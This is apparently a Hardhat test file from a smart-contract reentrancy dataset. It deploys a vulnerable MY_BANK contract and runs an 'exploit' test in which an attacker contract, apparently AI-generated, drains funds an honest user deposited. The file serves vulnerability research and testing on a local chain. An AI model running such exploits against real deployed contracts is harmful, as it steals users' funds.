const fs = require("fs");
const path = require("path");
const { expect } = require("chai");
const { ethers, network } = require("hardhat");

describe("MY_BANK reentrancy", function () {
  const base = path.join(
    __dirname,
    "../../artifacts/contracts/dataset/reentrancy/0xf015c35649c82f5467c9c74b7f28ee67665aad68.sol"
  );

  async function deployBank() {
    const logJson = JSON.parse(fs.readFileSync(path.join(base, "Log.json")));
    const LogF = await ethers.getContractFactory(logJson.abi, logJson.bytecode);
    const log = await LogF.deploy();
    await log.waitForDeployment();

    const bankJson = JSON.parse(fs.readFileSync(path.join(base, "MY_BANK.json")));
    const BankF = await ethers.getContractFactory(bankJson.abi, bankJson.bytecode);
    const bank = await BankF.deploy(await log.getAddress());
    await bank.waitForDeployment();
    return bank;
  }

  async function advanceTime(seconds) {
    await network.provider.send("evm_increaseTime", [seconds]);
    await network.provider.send("evm_mine", []);
  }

  it("functional check", async function () {
    const [user] = await ethers.getSigners();
    const bank = await deployBank();
    const addr = await bank.getAddress();

    const amount = ethers.parseEther("2");
    await (await bank.connect(user).Put(0, { value: amount })).wait();

    expect(await ethers.provider.getBalance(addr)).to.equal(amount);

    // Advance past the (now) unlockTime so the honest withdrawal is allowed.
    await advanceTime(60);

    const before = await ethers.provider.getBalance(user.address);
    const tx = await bank.connect(user).Collect(amount);
    const rc = await tx.wait();
    const gas = rc.gasUsed * rc.gasPrice;
    const after = await ethers.provider.getBalance(user.address);

    expect(await ethers.provider.getBalance(addr)).to.equal(0n);
    expect(after).to.equal(before + amount - gas);
  });

  it("exploit", async function () {
    const [deployer, honest] = await ethers.getSigners();
    const bank = await deployBank();
    const bankAddr = await bank.getAddress();

    // Honest user funds the bank.
    await (await bank.connect(honest).Put(0, { value: ethers.parseEther("5") })).wait();

    const attJson = JSON.parse(
      fs.readFileSync(
        path.join(
          __dirname,
          "../../artifacts/contracts/llm/0xf015c35649c82f5467c9c74b7f28ee67665aad68_attack.sol/Attacker.json"
        )
      )
    );
    const AttF = await ethers.getContractFactory(attJson.abi, attJson.bytecode);
    const attacker = await AttF.connect(deployer).deploy(bankAddr);
    await attacker.waitForDeployment();
    const attAddr = await attacker.getAddress();

    const invest = ethers.parseEther("1");

    // Step 1: deposit so our balance >= MinSum and unlockTime == now.
    await (await attacker.deposit({ value: invest })).wait();

    // Step 2: move into a later block so that now > unlockTime, then drain.
    await advanceTime(60);
    await (await attacker.attack()).wait();

    const stolen = await ethers.provider.getBalance(attAddr);
    // Attacker invested 1 ETH but walks away with far more (its deposit + stolen funds).
    expect(stolen).to.be.gt(invest);
    expect(await ethers.provider.getBalance(bankAddr)).to.be.lt(ethers.parseEther("5"));
  });
});
